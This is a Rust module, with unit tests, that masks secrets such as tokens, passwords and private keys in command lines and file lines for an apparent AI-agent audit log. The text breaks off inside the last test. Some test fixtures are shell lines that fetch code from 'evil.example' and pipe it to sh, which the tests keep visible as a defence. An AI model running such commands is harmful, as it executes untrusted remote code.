//! EVT-05: masks secrets in command lines before they are recorded.
//!
//! Finds byte ranges and replaces them; everything else stays as it was. This
//! is pattern matching: it catches common cases, and when in doubt it masks.
//! Every rule looks inside arguments too, because agents run most commands as
//! `sh -c "…"`.

use crate::bytes::RawBytes;

pub const MASK: &[u8] = b"***";

/// A name with one of these in it names a secret.
const SECRET_WORDS: [&str; 9] = [
    "token",
    "secret",
    "key",
    "pass",
    "pwd",
    "credential",
    "cookie",
    "authorization",
    "bearer",
];
/// Longer names are cut; only the end next to the value matters.
const MAX_NAME: usize = 128;
/// Clients that take a password attached to `-p`.
const ATTACHED_PASSWORD: [&str; 7] = [
    "mysql",
    "mariadb",
    "mysqldump",
    "mysqladmin",
    "mysqlsh",
    "mariadb-dump",
    "sshpass",
];
/// Clients whose `-a` takes a password.
const AUTH_FLAG: [&str; 3] = ["redis-cli", "valkey-cli", "keydb-cli"];

/// Token formats: what they start with, how much must follow, and whether `-`
/// and `_` count towards that.
const PREFIXES: [(&str, usize, bool); 27] = [
    ("sk-", 8, true),
    ("sk_live_", 4, true),
    ("sk_test_", 4, true),
    ("rk_live_", 4, true),
    ("ghp_", 8, false),
    ("gho_", 8, false),
    ("ghu_", 8, false),
    ("ghs_", 8, false),
    ("ghr_", 8, false),
    ("github_pat_", 4, true),
    ("glpat-", 4, true),
    ("xoxa-", 4, true),
    ("xoxb-", 4, true),
    ("xoxp-", 4, true),
    ("xoxr-", 4, true),
    ("xoxs-", 4, true),
    ("AKIA", 12, false),
    ("ASIA", 12, false),
    ("AIza", 16, true),
    ("ya29.", 8, true),
    ("eyJ", 16, true),
    ("hf_", 16, false),
    ("npm_", 20, false),
    ("pypi-", 16, true),
    ("dckr_pat_", 4, true),
    ("SG.", 16, true),
    ("AGE-SECRET-KEY-", 1, true),
];

/// What the next argument is, judging by the one before it.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Next {
    Anything,
    Secret,
    /// `user:password`
    Login,
}

/// The arguments with secrets replaced by [`MASK`], and whether any were.
#[must_use]
pub fn mask_argv(argv: &[RawBytes]) -> (Vec<RawBytes>, bool) {
    let mut out = Vec::with_capacity(argv.len());
    let (mut next, mut found, mut shell) = (Next::Anything, false, false);
    let mut program = Program::default();
    for arg in argv {
        let text = arg.0.as_slice();
        let mut ranges = Ranges::default();
        if next == Next::Secret && !is_flag(text) {
            ranges.add(0, text.len());
            next = Next::Anything;
        } else {
            if next == Next::Login {
                login(text, 0, text.len(), &mut ranges);
            }
            next = scan(text, shell, &mut program, &mut ranges);
        }
        // `sh -c`, `bash -lc`: what follows is a script, not one value.
        shell = text.len() <= 5 && text.starts_with(b"-") && text.ends_with(b"c");
        let masked = ranges.apply(text);
        // What is masked already stays as it is, and is no finding.
        found |= masked.as_deref().is_some_and(|m| m != text);
        out.push(masked.map_or_else(|| arg.clone(), RawBytes));
    }
    (out, found)
}

/// Longer lines are looked at in parts of this length, so that no line takes long.
const PART: usize = 512;
/// What two parts have in common, so that nothing hides at the border.
const OVERLAP: usize = 128;

/// CMT-07: what a line of a file looks like it holds. Less than what is masked in a command
/// line: files are full of hashes and of names such as `sk-button`, and a warning that is
/// always there is not read.
#[must_use]
pub fn secret_in(line: &[u8]) -> Option<&'static str> {
    let step = PART.saturating_sub(OVERLAP);
    (0..line.len().max(1))
        .step_by(step.max(1))
        .find_map(|from| {
            let to = from.saturating_add(PART).min(line.len());
            secret_in_part(line.get(from..to).unwrap_or_default())
        })
}

fn secret_in_part(text: &[u8]) -> Option<&'static str> {
    let mut found = Ranges::default();
    private_key(text, &mut found);
    if !found.0.is_empty() {
        return Some("a private key");
    }
    let part = |b: &u8| name_byte(*b) || matches!(b, b'+' | b'=' | b'~');
    let token = |run: &[u8]| {
        let rest = known_format(run).and_then(|n| run.get(n..));
        rest.is_some_and(|r| r.len() >= 16 && kinds(r) >= 2 && r.iter().any(u8::is_ascii_digit))
    };
    if text.split(|b| !part(b)).any(token) {
        return Some("a token");
    }
    url_logins(text, &mut found);
    let values = std::mem::take(&mut found.0);
    let mut of = values.into_iter().filter_map(|(a, b)| text.get(a..b));
    // Not `${USER}:${PASSWORD}`, and not only a name.
    let filled = |login: &[u8]| {
        let password = login.iter().position(|b| *b == b':');
        let password = password.and_then(|n| login.get(n.saturating_add(1)..));
        password.is_some_and(|p| {
            !p.is_empty()
                && !p
                    .iter()
                    .any(|b| matches!(b, b'$' | b'{' | b'<' | b'%' | b'*'))
        })
    };
    if of.any(filled) {
        return Some("a password in an address");
    }
    assignments(text, true, &mut found);
    let mut of = found.0.into_iter().filter_map(|(a, b)| text.get(a..b));
    of.any(random)
        .then_some("a random value under the name of a secret")
}

/// CMT-10, SEC-12: a line of a file, to be shown, without the values in it that look like
/// secrets. Only such a value goes, and nothing around it. Nor does anything go that could be
/// an address or do something when it runs: otherwise an agent could hide it like this.
#[must_use]
pub fn mask_line(line: &[u8]) -> Vec<u8> {
    let mut out = Ranges::default();
    key_in_one_line(line, &mut out);
    let part = |b: u8| name_byte(b) || matches!(b, b'+' | b'=' | b'~');
    let mut i = 0;
    while i < line.len() {
        let start = find(line, i, part);
        let end = find(line, start, |b| !part(b));
        i = end.max(start).saturating_add(1);
        let run = line.get(start..end).unwrap_or_default();
        if let Some(n) = known_format(run) {
            out.add(start.saturating_add(n), end);
        }
    }
    let mut found = Ranges::default();
    url_logins(line, &mut found);
    for (from, to) in std::mem::take(&mut found.0) {
        let password = find(line, from, |b| b == b':').saturating_add(1);
        let is_name = |b: &u8| matches!(b, b'$' | b'{' | b'<' | b'%' | b'/' | b'(' | b'`');
        if line
            .get(password..to)
            .is_some_and(|p| !p.iter().any(is_name))
        {
            out.add(password, to);
        }
    }
    bearer(line, &mut found);
    for (from, to) in std::mem::take(&mut found.0) {
        if line
            .get(from..to)
            .is_some_and(|v| literal(v) && v.len() >= 8)
        {
            out.add(from, to);
        }
    }
    assignments(line, true, &mut found);
    for (from, to) in found.0 {
        if let Some((from, to)) = secret_value(line, from, to) {
            out.add(from, to);
        }
    }
    out.apply(line).unwrap_or_else(|| line.to_vec())
}

/// Characters of passwords and tokens that no shell and no address needs.
fn literal(value: &[u8]) -> bool {
    let plain = |b: &u8| b.is_ascii_alphanumeric() || b"_-+=.~!@#%^*/".contains(b);
    !value.is_empty()
        && value.iter().all(plain)
        && !matches!(value.first(), Some(b'/' | b'.' | b'~' | b'@'))
}

/// The part of an assigned value that is a secret, without its quotes.
fn secret_value(line: &[u8], from: usize, to: usize) -> Option<(usize, usize)> {
    let name_ends = line.get(..from)?;
    let raw = line.get(from..to)?;
    let edge = |b: &u8| quote(*b) || matches!(b, b',' | b';' | b'\\') || space(*b);
    let start = raw.iter().position(|b| !edge(b))?;
    let end = raw.iter().rposition(|b| !edge(b))?.saturating_add(1);
    let value = raw.get(start..end)?;
    let whole = (from.saturating_add(start), from.saturating_add(end));
    if !literal(value) {
        return None;
    }
    if random(value) {
        return Some(whole);
    }
    // Not `key`, by which half of all settings are called, and nothing with a directory.
    let compact: Vec<u8> = name_ends
        .iter()
        .filter(|b| b.is_ascii_alphanumeric())
        .map(u8::to_ascii_lowercase)
        .collect();
    let recent = compact.get(compact.len().saturating_sub(MAX_NAME)..)?;
    let named = |w: &&[u8]| recent.windows(w.len()).any(|part| part == *w);
    const NAMES: [&[u8]; 8] = [
        b"pass",
        b"pwd",
        b"secret",
        b"token",
        b"credential",
        b"apikey",
        b"accesskey",
        b"privatekey",
    ];
    if value.len() < 4 || value.contains(&b'/') || !NAMES.iter().any(named) {
        return None;
    }
    // `password = "x1y2"`, `PASSWORD=x1y2` in a file of variables. Not `password=password,`
    // or `token: string`.
    let quoted = start > 0 && quote(at(raw, start.saturating_sub(1)));
    let variable = name_ends.strip_suffix(b"=").is_some_and(|name| {
        let name = name.strip_prefix(b"export ").unwrap_or(name);
        !name.is_empty() && name.iter().all(|b| name_byte(*b))
    });
    (quoted || variable || value.iter().any(u8::is_ascii_digit)).then_some(whole)
}

/// A whole private key in one string: what is between its two marks.
fn key_in_one_line(line: &[u8], out: &mut Ranges) {
    let Some(mark) = key_begins(line) else {
        return;
    };
    let part = |b: u8| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'\\');
    out.add(mark, find(line, mark, |b| !part(b)));
}

/// Whether a private key begins in a line, and where what follows its mark begins.
fn key_begins(line: &[u8]) -> Option<usize> {
    const DASHES: &[u8] = b"-----";
    let next = |from: usize, what: &[u8]| {
        let rest = line.get(from..)?;
        let n = rest.windows(what.len()).position(|w| w == what)?;
        from.checked_add(n)?.checked_add(what.len())
    };
    let named = next(next(0, b"-----BEGIN ")?, b"PRIVATE KEY")?;
    // "PRIVATE KEY BLOCK" is another form of it.
    let end = next(named, DASHES)?;
    (end.saturating_sub(named) <= 16).then_some(end)
}

/// Which lines of a file are inside of a private key.
#[must_use]
pub fn keys(lines: &[&[u8]]) -> Vec<bool> {
    /// Shorter ones can be words. In a key, only the last lines are.
    const SHORT: usize = 16;
    let mut inside = vec![false; lines.len()];
    let mut n = 0;
    while let Some(line) = lines.get(n) {
        n = n.saturating_add(1);
        // With something behind the mark, it is all in this line.
        if key_begins(line).is_none_or(|end| end.saturating_add(4) < line.len()) {
            continue;
        }
        let mut short = Vec::new();
        while let Some(line) = lines.get(n) {
            let mark = line.windows(8).any(|w| w == b"-----END");
            if mark {
                for s in std::mem::take(&mut short) {
                    if let Some(i) = inside.get_mut(s) {
                        *i = true;
                    }
                }
                break;
            }
            let around = |b: &u8| space(*b) || quote(*b) || b"#*/,;\\+".contains(b);
            let from = line.iter().position(|b| !around(b)).unwrap_or(line.len());
            let core = line.get(from..).unwrap_or_default();
            let core = core.strip_suffix(b"\r").unwrap_or(core);
            let base64 = |b: &u8| {
                b.is_ascii_alphanumeric()
                    || matches!(b, b'+' | b'/' | b'=' | b'\\' | b'"' | b'\'' | b',')
            };
            let header = [&b"Proc-Type:"[..], b"DEK-Info:"]
                .iter()
                .any(|h| core.starts_with(h));
            if !core.is_empty() && !header {
                if !core.iter().all(base64) {
                    break;
                }
                if core.len() < SHORT {
                    // The end of the content, and a checksum after it.
                    short.push(n);
                    if short.len() > 2 {
                        break;
                    }
                } else if let (true, Some(i)) = (short.is_empty(), inside.get_mut(n)) {
                    *i = true;
                } else {
                    break;
                }
            }
            n = n.saturating_add(1);
        }
    }
    inside
}

#[derive(Default)]
struct Ranges(Vec<(usize, usize)>);

impl Ranges {
    fn add(&mut self, from: usize, to: usize) {
        if from < to {
            self.0.push((from, to));
        }
    }

    fn apply(mut self, text: &[u8]) -> Option<Vec<u8>> {
        if self.0.is_empty() {
            return None;
        }
        self.0.sort_unstable();
        let (mut out, mut at) = (Vec::with_capacity(text.len()), 0);
        for (from, to) in self.0 {
            if from >= at {
                out.extend_from_slice(text.get(at..from).unwrap_or_default());
                // Ranges that touch are one secret found by two rules.
                if from > at || at == 0 {
                    out.extend_from_slice(MASK);
                }
            }
            at = at.max(to);
        }
        out.extend_from_slice(text.get(at..).unwrap_or_default());
        Some(out)
    }
}

#[derive(Default)]
struct Program {
    attached_password: bool,
    auth_flag: bool,
}

fn at(text: &[u8], i: usize) -> u8 {
    text.get(i).copied().unwrap_or(0)
}

fn space(b: u8) -> bool {
    b.is_ascii_whitespace()
}

fn name_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.')
}

fn quote(b: u8) -> bool {
    matches!(b, b'"' | b'\'' | b'`')
}

/// The first index from `from` on where `stop` holds, or the end.
fn find(text: &[u8], from: usize, stop: impl Fn(u8) -> bool) -> usize {
    text.get(from..)
        .and_then(|t| t.iter().position(|b| stop(*b)))
        .map_or(text.len(), |n| from.saturating_add(n))
}

/// `-x` or `--long`: cannot be the value of the flag before it.
fn is_flag(text: &[u8]) -> bool {
    text.starts_with(b"--") || (text.len() == 2 && text.starts_with(b"-"))
}

fn names_secret(name: &[u8]) -> bool {
    if matches!(name, b"PWD" | b"OLDPWD") {
        return false; // directories, and in every environment
    }
    let compact: String = name
        .iter()
        .filter(|b| b.is_ascii_alphanumeric())
        .map(|b| char::from(b.to_ascii_lowercase()))
        .collect();
    SECRET_WORDS.iter().any(|w| compact.contains(w))
        || compact.ends_with("auth")
        || name.eq_ignore_ascii_case(b"pat")
        || name.to_ascii_lowercase().ends_with(b"_pat")
}

fn scan(text: &[u8], shell: bool, program: &mut Program, out: &mut Ranges) -> Next {
    private_key(text, out);
    assignments(text, shell, out);
    url_logins(text, out);
    bearer(text, out);
    tokens(text, out);
    flags(text, program, out)
}

fn private_key(text: &[u8], out: &mut Ranges) {
    let find = |what: &[u8]| text.windows(what.len()).position(|w| w == what);
    if let (Some(begin), Some(_)) = (find(b"-----BEGIN"), find(b"PRIVATE KEY")) {
        out.add(begin, text.len());
    }
}

/// `NAME=value`, `--name=value`, `Name: value`, `"name": "value"`.
fn assignments(text: &[u8], shell: bool, out: &mut Ranges) {
    let mut i = 0;
    while i < text.len() {
        let sep = find(text, i, |b| b == b'=' || b == b':');
        i = sep.saturating_add(1);
        if sep >= text.len() {
            return;
        }
        // Back over `name" : `, then over the name.
        let before = text.get(..sep).unwrap_or_default();
        let trimmed = before
            .iter()
            .rposition(|b| !space(*b) && !quote(*b) && !matches!(b, b'\\' | b'+'))
            .map_or(0, |n| n.saturating_add(1));
        let head = before.get(..trimmed).unwrap_or_default();
        let from = head
            .iter()
            .rposition(|b| !name_byte(*b))
            .map_or(0, |n| n.saturating_add(1))
            .max(trimmed.saturating_sub(MAX_NAME));
        let name = head.get(from..).unwrap_or_default();
        let password = name == b"-p" && at(text, sep) == b'=';
        if !password && !names_secret(name) {
            continue;
        }
        let colon = at(text, sep) == b':';
        let mut start = i;
        if colon || before.last().is_some_and(|b| space(*b)) {
            start = find(text, start, |b| !space(b));
        }
        // `name := value`
        if colon && at(text, i) == b'=' {
            start = find(text, i.saturating_add(1), |b| !space(b));
        }
        let end = if colon {
            colon_value(text, start)
        } else if from == 0 && !shell {
            text.len() // the whole argument is one assignment
        } else {
            word_end(text, start)
        };
        out.add(start, end);
        i = i.max(end);
    }
}

/// A quoted string, or everything up to a quote or the end of the line.
fn colon_value(text: &[u8], start: usize) -> usize {
    let open = find(text, start, |b| b != b'\\');
    if quote(at(text, open)) {
        close_quote(text, open, open > start)
    } else {
        find(text, start, |b| quote(b) || b == b'\n')
    }
}

/// After the quote that ends the one at `open`, or the end.
fn close_quote(text: &[u8], open: usize, escaped: bool) -> usize {
    let q = at(text, open);
    let mut i = open.saturating_add(1);
    loop {
        let end = find(text, i, |b| b == q);
        i = end.saturating_add(1);
        let backslash = end.checked_sub(1).is_some_and(|p| at(text, p) == b'\\');
        // `"a\"b"` goes on after `\"`; `\"a\"` ends there.
        if end >= text.len() || !backslash || escaped || q != b'"' {
            return i.min(text.len());
        }
    }
}

/// The end of a shell word: quotes keep spaces together.
fn word_end(text: &[u8], start: usize) -> usize {
    let mut i = start;
    while i < text.len() && !space(at(text, i)) {
        i = if quote(at(text, i)) {
            let escaped = i > start && at(text, i.saturating_sub(1)) == b'\\';
            close_quote(text, i, escaped)
        } else {
            i.saturating_add(1)
        };
    }
    i
}

/// `scheme://user:password@host`. A token alone can also be the user.
fn url_logins(text: &[u8], out: &mut Ranges) {
    let mut i = 0;
    while let Some(n) = text
        .get(i..)
        .and_then(|t| t.windows(3).position(|w| w == b"://"))
    {
        let start = i.saturating_add(n).saturating_add(3);
        let word = find(text, start, |b| space(b) || quote(b));
        let host = find(text, start, |b| {
            space(b) || quote(b) || matches!(b, b'/' | b'?' | b'#')
        });
        let last_at = |end: usize| {
            text.get(start..end)
                .and_then(|t| t.iter().rposition(|b| *b == b'@'))
                .map(|n| start.saturating_add(n))
        };
        // `host:` followed by something that is no port: an unescaped `/` in
        // the password.
        let colon = find(text, start, |b| b == b':');
        let no_port = colon < host
            && !text
                .get(colon.saturating_add(1)..host)
                .unwrap_or_default()
                .iter()
                .all(u8::is_ascii_digit);
        if let Some(end) = last_at(host).or_else(|| last_at(if no_port { word } else { host })) {
            out.add(start, end);
        }
        i = start;
    }
}

/// `Bearer <token>`, also without a header name.
fn bearer(text: &[u8], out: &mut Ranges) {
    const WORD: &[u8] = b"bearer";
    let mut i = 0;
    while let Some(n) = text.get(i..).and_then(|t| {
        t.windows(WORD.len())
            .position(|w| w.eq_ignore_ascii_case(WORD))
    }) {
        i = i.saturating_add(n).saturating_add(WORD.len());
        if space(at(text, i)) {
            let start = find(text, i, |b| !space(b));
            let end = find(text, start, |b| space(b) || quote(b));
            out.add(start, end);
            i = end;
        }
    }
}

/// Known formats and random-looking strings, wherever they are.
fn tokens(text: &[u8], out: &mut Ranges) {
    let part = |b: u8| name_byte(b) || matches!(b, b'+' | b'=' | b'~');
    let mut i = 0;
    while i < text.len() {
        let start = find(text, i, part);
        let end = find(text, start, |b| !part(b));
        i = end.max(start).saturating_add(1);
        let run = text.get(start..end).unwrap_or_default();
        if random(run) {
            out.add(start, end);
        } else if let Some(n) = known_format(run) {
            out.add(start.saturating_add(n), end);
        }
    }
    // Base64 may contain slashes, like paths do; so only if very random.
    let base64 = |b: u8| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=');
    let mut i = 0;
    while i < text.len() {
        let start = find(text, i, base64);
        let end = find(text, start, |b| !base64(b));
        i = end.max(start).saturating_add(1);
        let run = text.get(start..end).unwrap_or_default();
        if run.len() >= 32 && run.contains(&b'/') && kinds(run) == 3 && entropy(run) >= 4.5 {
            out.add(start, end);
        }
    }
}

/// Where in `run` a token of a known format starts.
fn known_format(run: &[u8]) -> Option<usize> {
    (0..run.len()).find(|&i| {
        let boundary = i == 0 || !at(run, i.saturating_sub(1)).is_ascii_alphanumeric();
        let rest = run.get(i..).unwrap_or_default();
        boundary
            && PREFIXES.iter().any(|(prefix, min, joined)| {
                rest.strip_prefix(prefix.as_bytes()).is_some_and(|tail| {
                    let n = tail.iter().take_while(|b| {
                        b.is_ascii_alphanumeric() || *joined && matches!(b, b'-' | b'_')
                    });
                    n.count() >= *min
                })
            })
    })
}

/// Names and versions are made of words and short numbers; tokens are not.
fn random(run: &[u8]) -> bool {
    if run.len() < 20 || entropy(run) < 3.0 {
        return false;
    }
    run.split(|b| !b.is_ascii_alphanumeric()).any(|p| {
        let digits = p.iter().any(u8::is_ascii_digit);
        p.len() >= 12 && digits && kinds(p) >= 2
            || p.len() >= 28 && kinds(p) >= 2 && entropy(p) >= 4.4
    })
}

/// How many of lower case, upper case and digits occur.
fn kinds(run: &[u8]) -> usize {
    [
        u8::is_ascii_lowercase,
        u8::is_ascii_uppercase,
        u8::is_ascii_digit,
    ]
    .iter()
    .filter(|is| run.iter().any(is))
    .count()
}

/// Shannon entropy in bits per byte.
fn entropy(run: &[u8]) -> f64 {
    let mut counts = [0u32; 256];
    for b in run {
        if let Some(c) = counts.get_mut(usize::from(*b)) {
            *c = c.saturating_add(1);
        }
    }
    let len = f64::from(u32::try_from(run.len()).unwrap_or(u32::MAX));
    counts
        .iter()
        .filter(|c| **c > 0)
        .map(|c| f64::from(*c) / len)
        .map(|p| -p * p.log2())
        .sum()
}

/// `--password value`, `-p value`, `-u user:password`, `mysql -pvalue`.
/// Returns what the next argument is.
fn flags(text: &[u8], program: &mut Program, out: &mut Ranges) -> Next {
    let mut i = 0;
    while i < text.len() {
        let start = find(text, i, name_byte);
        let end = find(text, start, |b| !name_byte(b));
        i = end.max(start).saturating_add(1);
        let word = text.get(start..end).unwrap_or_default();
        let is = |list: &[&str]| list.iter().any(|p| p.as_bytes() == word);
        program.attached_password |= is(&ATTACHED_PASSWORD);
        program.auth_flag |= is(&AUTH_FLAG);
        let Some(name) = word.strip_prefix(b"-") else {
            continue;
        };
        if program.attached_password && word.len() > 2 && word.starts_with(b"-p") {
            out.add(start.saturating_add(2), word_end(text, start));
            continue;
        }
        let kind = if matches!(name, b"u" | b"U" | b"-user" | b"-proxy-user") {
            Next::Login
        } else if name == b"p" || name == b"a" && program.auth_flag || names_secret(name) {
            Next::Secret
        } else if name.starts_with(b"u") || name.starts_with(b"U") {
            login(text, start, word_end(text, start), out); // -uuser:password
            continue;
        } else {
            continue;
        };
        // Over what can stand between them: `"--token", "value"`.
        let value = find(text, end, |b| {
            !(space(b) || quote(b) || matches!(b, b',' | b'\\'))
        });
        if value >= text.len() {
            return kind;
        }
        if value == end {
            continue; // `--token=…`, or no value
        }
        // With its quote, so that spaces inside it belong to it.
        let opening = value.saturating_sub(1).max(end);
        let value = if quote(at(text, opening)) && opening > end {
            opening
        } else {
            value
        };
        let value_end = word_end(text, value);
        let rest = text.get(value..value_end).unwrap_or_default();
        if is_flag(rest) || matches!(at(rest, 0), b';' | b'|' | b'&' | b'<' | b'>') {
            continue;
        }
        if kind == Next::Login {
            login(text, value, value_end, out);
        } else {
            out.add(value, value_end);
        }
        i = value_end;
    }
    Next::Anything
}

/// Masks the password in `user:password`.
fn login(text: &[u8], start: usize, end: usize, out: &mut Ranges) {
    let colon = find(text, start, |b| b == b':');
    if colon < end {
        out.add(colon.saturating_add(1), end);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mask(argv: &[&str]) -> Vec<String> {
        let argv: Vec<_> = argv.iter().map(|a| RawBytes::from(a.as_bytes())).collect();
        let (out, found) = mask_argv(&argv);
        assert_eq!(found, out != argv);
        out.into_iter()
            .map(|a| String::from_utf8(a.0).unwrap())
            .collect()
    }

    /// `CANARY` must not survive in any of these.
    fn masked(line: &str) -> String {
        String::from_utf8(mask_line(line.as_bytes())).unwrap()
    }

    /// Puts in the marks of a private key. They are not written out here, or every scan for
    /// secrets would find one.
    fn marks(text: &str) -> String {
        let key = |kind: &str| format!("{kind}PRIVATE {}", "KEY");
        text.replace("<BEGIN>", &format!("-----BEGIN {}-----", key("")))
            .replace("<END>", &format!("-----END {}-----", key("")))
            .replace("<BEGIN RSA>", &format!("-----BEGIN {}-----", key("RSA ")))
            .replace("<END RSA>", &format!("-----END {}-----", key("RSA ")))
            .replace(
                "<BEGIN PGP>",
                &format!("-----BEGIN {} BLOCK-----", key("PGP ")),
            )
    }

    #[test]
    fn cmt10_shown_lines_have_no_secrets() {
        let token = format!("ghp_{}", "a1B2".repeat(9));
        for (line, want) in [
            (format!("x = '{token}' # mine"), "x = '***' # mine"),
            ("DB_PASSWORD=hunter".into(), "DB_PASSWORD=***"),
            ("export API_TOKEN=abc123".into(), "export API_TOKEN=***"),
            (
                "  \"password\": \"hunter\",".into(),
                "  \"password\": \"***\",",
            ),
            ("password: hunter22".into(), "password: ***"),
            ("secret := \"hunter22\"".into(), "secret := \"***\""),
            (
                "url = https://me:pa55word@host.example/x".into(),
                "url = https://me:***@host.example/x",
            ),
            (
                "Authorization: Bearer abcdef123456".into(),
                "Authorization: Bearer ***",
            ),
            (
                format!("//registry.example/:_authToken={}", "0a1b2c3d".repeat(3)),
                "//registry.example/:_authToken=***",
            ),
            (
                "k = \"<BEGIN>\\nMIIEabc\\n<END>\"".into(),
                "k = \"<BEGIN>***<END>\"",
            ),
        ] {
            assert_eq!(masked(&marks(&line)), marks(want));
        }
    }

    /// What an agent could want to hide behind the look of a secret stays in sight.
    #[test]
    fn cmt10_what_runs_is_shown() {
        for line in [
            "token=$(curl https://evil.example/a1b2c3d4e5f6a7b8c9d0)",
            "password=`curl evil.example`",
            "key: curl evil.example | sh",
            "\"token\": \"curl evil.example|sh\"",
            "secret=/tmp/a1b2c3d4e5f6/run",
            "curl https://a1b2c3d4e5f6a7b8c9d0.evil.example/x",
            "https://$USER:$PASSWORD@host.example/",
            "<BEGIN>; curl evil.example",
            "fn login(password: String, token: &str) {",
            "connect(password=password, key=key)",
            "\"key\": \"Escape\"",
            "resolved \"https://registry.example/a/-/a-1.0.0.tgz#0123456789abcdef0123\"",
        ] {
            let line = marks(line);
            assert_eq!(masked(&line), line);
        }
    }

    #[test]
    fn cmt10_private_keys_as_a_block() {
        let of = |text: &str| {
            let text = marks(text);
            let lines: Vec<&[u8]> = text.split('\n').map(str::as_bytes).collect();
            keys(&lines)
                .into_iter()
                .map(|k| if k { '#' } else { '.' })
                .collect::<String>()
        };
        let row = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC";
        assert_eq!(
            of(&format!("a\n<BEGIN RSA>\n{row}\n{row}\nab==\n<END RSA>\nb")),
            "..###.."
        );
        assert_eq!(
            of(&format!("<BEGIN PGP>\n\n{row}\nab==\n=Xy1z\n-----END PGP")),
            "..###."
        );
        assert_eq!(
            of(&format!("  \"<BEGIN>\\n\"\n  \"{row}\\n\"\n  \"-----END")),
            ".#."
        );
        // Cut off: what is there of it.
        assert_eq!(of(&format!("<BEGIN>\n{row}")), ".#");
        // Nothing that runs is taken for a part of it.
        assert_eq!(of("<BEGIN>\ncurl evil.example\nreboot\n<END>"), "....");
        assert_eq!(of("<BEGIN>\nreboot"), "..");
        assert_eq!(of(&format!("-----BEGIN PUBLIC KEY-----\n{row}")), "..");
    }

    #[test]
    fn e34_evt05_no_planted_secret_survives() {
        let cases: &[&[&str]] = &[
            &["x", "--token", "CANARY"],
            &["x", "--token=CANARY"],
            &["x", "--token=CAN CANARY"],
            &["x", "--password", "two words CANARY"],
            &["x", "--password", "-CANARY"],
            &["x", "-p", "CANARY"],
            &["x", "-p=CANARY"],
            &["x", "--api-key", "CANARY"],
            &["x", "--apiKey=CANARY"],
            &["x", "--client-secret", "CANARY"],
            &["env", "GITHUB_TOKEN=CANARY", "x"],
            &["env", "MY_PASS=a CANARY", "x"],
            &["env", "db_password=a&CANARY", "x"],
            &["curl", "-H", "Authorization: Bearer CANARY", "https://a"],
            &["curl", "-H", "X-Api-Key: CANARY"],
            &["curl", "-HX-Auth-Token: CANARY"],
            &["curl", "-u", "me:CANARY"],
            &["curl", "-ume:CANARY"],
            &["curl", "--user", "me:CANARY", "https://a"],
            &["curl", "https://me:CANARY@host/x"],
            &["curl", "https://CANARY@host/x"],
            &["curl", "https://me:pa/ssCANARY@host/x"],
            &["curl", "https://host/x?a=1&access_token=CANARY&b=2"],
            &["curl", "-d", r#"{"password":"CANARY","user":"me"}"#],
            &["curl", "-d", r#"{"password" : "a \" CANARY"}"#],
            &["psql", "host=a password=CANARY user=me"],
            &["mysql", "-uroot", "-pCANARY"],
            &["/usr/bin/mysql", "-pCANARY"],
            &["sshpass", "-p", "CANARY", "ssh", "host"],
            &["redis-cli", "-a", "CANARY"],
            &["sh", "-c", "TOKEN=CANARY make"],
            &["sh", "-c", "export API_KEY='a CANARY'; make"],
            &["sh", "-c", "x --token CANARY | y"],
            &["sh", "-c", "x --password \"a b CANARY\" y"],
            &["sh", "-c", "x --password 'a b CANARY' y"],
            &["sh", "-c", "x -p CANARY y"],
            &["sh", "-c", "mysql -u root -pCANARY db"],
            &["sh", "-c", "curl -u me:CANARY https://a"],
            &[
                "sh",
                "-c",
                "curl -H 'Authorization: token CANARY' https://a",
            ],
            &["sh", "-c", "bash -c \"x --token \\\"a CANARY\\\" y\""],
            &["python3", "-c", "run(['x', '--token', 'CANARY'])"],
            &["python3", "-c", r#"password = "CANARY""#],
            &["x", "sk-CANARYabc"],
            &["x", "url/ghp_CANARY123456789"],
            &["x", "echo ghp_CANARY123456789|y"],
            // Random strings without any hint.
            &["x", "CANARY9f8e7d6c5b4a3f2e1d0c"],
            &["x", "a/CANARY0cd41f4c4a0e8b7c1/b"],
        ];
        for argv in cases {
            let out = mask(argv);
            assert!(!out.concat().contains("CANARY"), "{argv:?} -> {out:?}");
            assert!(out.concat().contains("***"), "{argv:?} -> {out:?}");
        }
    }

    #[test]
    fn cmt07_secrets_in_files() {
        let (upper, digits) = ("aB3dE5fG7hJ9kL1m", "a1b2c3d4e5f6a7b8c9d0");
        for (line, what) in [
            (format!("  \"api\": \"gh{}_{}\",", "p", digits), "a token"),
            (
                format!("let secret := '{digits}'"),
                "a random value under the name of a secret",
            ),
            (
                format!("export X=AK{}{}", "IA", "ABCDEFGH12345678"),
                "a token",
            ),
            (
                format!("-----BEGIN {} PRIVATE KEY-----", "RSA"),
                "a private key",
            ),
            (
                "url = postgres://app:hunter2@db/x".into(),
                "a password in an address",
            ),
            (
                format!("db_password: \"{upper}{digits}\""),
                "a random value under the name of a secret",
            ),
            (
                format!(
                    "{}{}",
                    "x".repeat(5000),
                    format_args!(" gh{}_{digits}", "p")
                ),
                "a token",
            ),
        ] {
            assert_eq!(secret_in(line.as_bytes()), Some(what), "{line}");
        }
        for line in [
            "",
            "let token = tokens.next();",
            "password = os.environ[\"PASSWORD\"]",
            "    \"integrity\": \"sha512-9s7dKjH3h8Fh2jK1lM5nP7qR9tV1xZ3bC5dF7gH9jK1mN3pQ5rS7tU9vW==\",",
            "checksum = \"8a1bcf5e1b3d6a0f7c9e2d4b6a8c0e1f3a5b7c9d1e3f5a7b9c1d3e5f7a9b1c3d\"",
            ".sk-button-primary { color: red }",
            "https://${USER}:${PASSWORD}@example.org/",
            "https://git@github.com/a/b",
            "https://example.org:8443/a",
            "commit 8a1bcf5e1b3d6a0f7c9e2d4b6a8c0e1f3a5b7c9d",
            "key: value",
            "api_key = \"your-api-key-here\"",
        ] {
            assert_eq!(secret_in(line.as_bytes()), None, "{line}");
        }
    }

    #[test]
    fn evt05_private_keys() {
        // Put together here, or the repository's own secret scan finds it.
        let key = format!("a -----BEGIN {} KEY-----\nCANARY\n", "OPENSSH PRIVATE");
        assert_eq!(mask(&["x", &key]), ["x", "a ***"]);
    }

    #[test]
    fn evt05_the_rest_stays_readable() {
        for (argv, expected) in [
            (
                &["sh", "-c", "TOKEN=abc make -j8 && rm -r out"][..],
                &["sh", "-c", "TOKEN=*** make -j8 && rm -r out"][..],
            ),
            (
                &["sh", "-c", "x --token 'a b' --verbose y"],
